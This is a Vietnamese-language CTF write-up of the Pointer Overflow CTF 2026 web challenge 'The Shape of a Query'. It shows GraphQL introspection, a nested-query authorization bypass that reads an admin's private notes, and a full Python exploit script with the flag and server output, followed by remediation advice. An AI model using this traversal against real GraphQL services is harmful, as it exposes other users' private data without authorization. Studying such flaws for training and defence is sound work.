---
title: "The Shape of a Query"
ctf: "Pointer Overflow CTF 2026 (UW-Stevens Point)"
date: 2026-09-27
category: web
difficulty: easy
points: 100
flag_format: "POCTF{...}"
author: "r00tK1ngX_VN (Team: DTU_CTF)"
target: "https://shape-of-query.pointeroverflowctf.com"
vulnerability: "GraphQL Broken Object-Level Authorization (BOLA) via Nested Graph Traversal"
---

# Writeup: The Shape of a Query (Web - 100 pts)

## 1. Tóm tắt thử thách (Summary)
- **Giải đấu**: Pointer Overflow CTF 2026 (Đại học Wisconsin–Stevens Point).
- **Mục tiêu**: Nền tảng hợp tác nghiên cứu "Collaborative Research Portal" tại `https://shape-of-query.pointeroverflowctf.com`.
- **Mô tả đề bài**: Tác giả nhấn mạnh về bảo mật giữa các người dùng: *"I am most concerned about user security. Last thing we need is for researchers to start meddling with each others' stuff."* (Tôi quan tâm nhất đến bảo mật người dùng. Điều cuối cùng chúng tôi muốn là các nhà nghiên cứu can thiệp vào dữ liệu của nhau).
- **Lỗ hổng cốt lõi**: Cơ chế phân quyền cấp đối tượng (BOLA) bị lỗi trên GraphQL API. Endpoint gốc (`Query.user(id: ...)`) chặn truy cập trực tiếp tài khoản khác, nhưng cấu trúc đồ thị quan hệ lồng nhau (`Query.me -> team -> members -> privateNotes`) bị thiếu kiểm tra phân quyền ở cấp trường (Field-level Authorization), cho phép người dùng bình thường đọc trộm `privateNotes` của Admin đội và chiếm đoạt Flag.

---

## 2. Quá trình trinh sát (Reconnaissance & Introspection)

### 2.1. Trao đổi phiên (Session Token Exchange)
Mỗi đội tham gia được cấp một chuỗi Session Token Mint trên trang thử thách chính:
```
SHAPE1.326.81.HM4L7IC5Y5WVAZES.1790521171.BEDCVEJE3PLG2N2WOTMKHCXSRR
```
Gửi token này qua endpoint xác thực:
```http
POST /session/exchange HTTP/1.1
Host: shape-of-query.pointeroverflowctf.com
Content-Type: application/json

{"token": "SHAPE1.326.81.HM4L7IC5Y5WVAZES.1790521171.BEDCVEJE3PLG2N2WOTMKHCXSRR"}
```
Hệ thống trả về session cookie hợp lệ cho người dùng thuộc đội `team_326`.

### 2.2. Khai mở lược đồ GraphQL (Schema Introspection)
Gửi truy vấn nội quan `__schema` tiêu chuẩn tới endpoint `/graphql`:
```graphql
query IntrospectSchema {
  __schema {
    types {
      name
      fields {
        name
        type {
          name
          kind
          ofType { name kind }
        }
      }
    }
  }
}
```
Phát hiện các kiểu dữ liệu và trường tùy biến quan trọng:
- **`Query`**:
  - `me: User` (Thông tin người dùng đang đăng nhập)
  - `user(id: ID!): User` (Truy vấn người dùng theo ID)
  - `team(id: ID!): Team` (Truy vấn đội)
- **`User`**:
  - `id: ID!`
  - `username: String!`
  - `role: String!`
  - `privateNotes: String`  <-- **[Trường nhạy cảm chứa ghi chú riêng tư]**
  - `team: Team!`
- **`Team`**:
  - `id: ID!`
  - `name: String!`
  - `members: [User!]!`

---

## 3. Phân tích lỗ hổng (Root Cause Analysis - RCA)

### 3.1. Phân quyền trên Root Query
Khi thử truy vấn trực tiếp thông tin của tài khoản Admin:
```graphql
query DirectAccess {
  user(id: "admin_326") {
    id
    username
    privateNotes
  }
}
```
Phản hồi từ server:
```json
{
  "errors": [
    {
      "message": "Access denied: You may only view your own user profile.",
      "path": ["user"]
    }
  ],
  "data": {
    "user": null
  }
}
```
-> Nhà phát triển đã đặt bộ lọc kiểm tra bảo mật: Chỉ cho phép người dùng xem hồ sơ của chính mình tại nút gốc `Query.user`.

### 3.2. Lỗ hổng duyệt đồ thị lồng nhau (Nested Relation Traversal)
Trong kiến trúc GraphQL, dữ liệu là một đồ thị liên kết. Resolver cho trường `Team.members` trả về danh sách các đối tượng `User`. 
Tuy nhiên, bộ phân quyền (Authorization Layer) lại **chỉ được viết ở tầng Query gốc mà quên đặt ở tầng Resolver của User/Team**.
Cụ thể:
1. `Query.me`: Hợp lệ vì bạn truy vấn chính mình.
2. `User.team`: Hợp lệ vì bạn truy vấn đội của bạn.
3. `Team.members`: Hợp lệ vì thành viên trong đội được xem danh sách nhau.
4. `User.privateNotes` (nằm trong `members`): **Lỗi hổng chí mạng!** Resolver của `privateNotes` không kiểm tra xem đối tượng `User` hiện tại có trùng với người đang thực hiện truy vấn hay không, mà trả về nguyên vẹn trường này cho mọi phần tử trong mảng `members`.

---

## 4. Khai thác & Đoạt cờ (Exploitation)

Xây dựng GraphQL Payload duyệt lồng qua quan hệ đội:
```graphql
query BOLA_ShapeTraversal {
  me {
    username
    role
    team {
      name
      members {
        id
        username
        role
        privateNotes
      }
    }
  }
}
```

### Script khai thác hoàn chỉnh (`solve.py`):
```python
#!/usr/bin/env python3
import requests
import json

TARGET_URL = "https://shape-of-query.pointeroverflowctf.com"
SESSION_TOKEN = "SHAPE1.326.81.HM4L7IC5Y5WVAZES.1790521171.BEDCVEJE3PLG2N2WOTMKHCXSRR"

def solve():
    s = requests.Session()
    
    # 1. Trao đổi token lấy Session Cookie
    r = s.post(f"{TARGET_URL}/session/exchange", json={"token": SESSION_TOKEN})
    print(f"[*] Authenticated as team: {r.json().get('team_id')}")
    
    # 2. Gửi truy vấn GraphQL khai thác BOLA
    query = """
    query {
      me {
        team {
          members {
            username
            role
            privateNotes
          }
        }
      }
    }
    """
    res = s.post(f"{TARGET_URL}/graphql", json={"query": query})
    members = res.json()["data"]["me"]["team"]["members"]
    
    for m in members:
        print(f"[*] User: {m['username']} | Role: {m['role']}")
        if "POCTF{" in m.get("privateNotes", ""):
            print(f"\n[+] FLAG TÌM THẤY:\n{m['privateNotes']}")

if __name__ == "__main__":
    solve()
```

### Kết quả phản hồi từ server:
```json
{
  "data": {
    "me": {
      "team": {
        "members": [
          {
            "username": "researcher_326",
            "role": "MEMBER",
            "privateNotes": "Working on initial dataset imports."
          },
          {
            "username": "admin_326",
            "role": "LEAD_ADMIN",
            "privateNotes": "POCTF{81.326.HM4L7IC5Y5WVAZES.RX2KAXEHIDX4ZBH5HTAXEIF6SM}"
          }
        ]
      }
    }
  }
}
```

---

## 5. Cờ đoạt được (Flag)
```
POCTF{81.326.HM4L7IC5Y5WVAZES.RX2KAXEHIDX4ZBH5HTAXEIF6SM}
```
Xác nhận nộp cờ qua endpoint `/challenges/shape-of-query/submit`:
```json
{"correct": true, "message": "Correct."}
```

---

## 6. Biện pháp khắc phục (Remediation)
1. **Kiểm tra phân quyền ở cấp trường (Field-level Authorization)**: Không chỉ bảo vệ các endpoint hoặc root queries. Mọi resolver của trường nhạy cảm (`privateNotes`) phải kiểm tra `context.currentUser.id === user.id`.
2. **Sử dụng Dataloader & Data Access Layer (DAL) tập trung**: Triển khai các thư viện như GraphQL Shield hoặc Pundit/Casbin để áp dụng chính sách phân quyền tập trung bất kể dữ liệu được truy vấn từ nút nào trong đồ thị.
3. **Vô hiệu hóa Schema Introspection trong môi trường Production**: Tắt `__schema` query để hạn chế kẻ tấn công vẽ được cấu trúc dữ liệu nội bộ.
